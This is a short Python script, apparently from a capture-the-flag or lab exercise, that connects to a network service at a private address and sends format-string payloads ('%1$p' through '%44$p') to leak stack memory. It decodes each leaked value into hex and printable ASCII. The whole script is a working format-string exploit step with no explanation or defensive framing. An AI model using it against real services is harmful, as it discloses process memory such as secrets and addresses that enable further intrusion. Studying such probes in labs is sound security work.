import socket

def test(payload):
    s = socket.socket()
    s.settimeout(5)
    s.connect(('172.31.102.101', 10157))
    s.recv(1024)
    s.sendall(payload + b'\n')
    resp = b""
    while True:
        try:
            chunk = s.recv(1024)
            if not chunk:
                break
            resp += chunk
        except Exception:
            break
    s.close()
    return resp

print("--- Dumping stack entries ---")
for i in range(1, 45):
    p = f"%{i}$p".encode()
    r = test(p).decode('latin1', errors='ignore')
    if "LOG: " in r:
        val = r.split("LOG: ")[1].split("\n")[0].strip()
        try:
            if val.startswith("0x"):
                raw_hex = val[2:]
                if len(raw_hex) % 2 == 1:
                    raw_hex = "0" + raw_hex
                b = bytes.fromhex(raw_hex)[::-1]
                ascii_repr = "".join(chr(c) if 32 <= c <= 126 else "." for c in b)
                print(f"{i:2d}: {val:<18} -> {ascii_repr}")
            else:
                print(f"{i:2d}: {val}")
        except Exception as e:
            print(f"{i:2d}: {val} ({e})")
    else:
        print(f"{i:2d}: No LOG: in response: {repr(r)}")
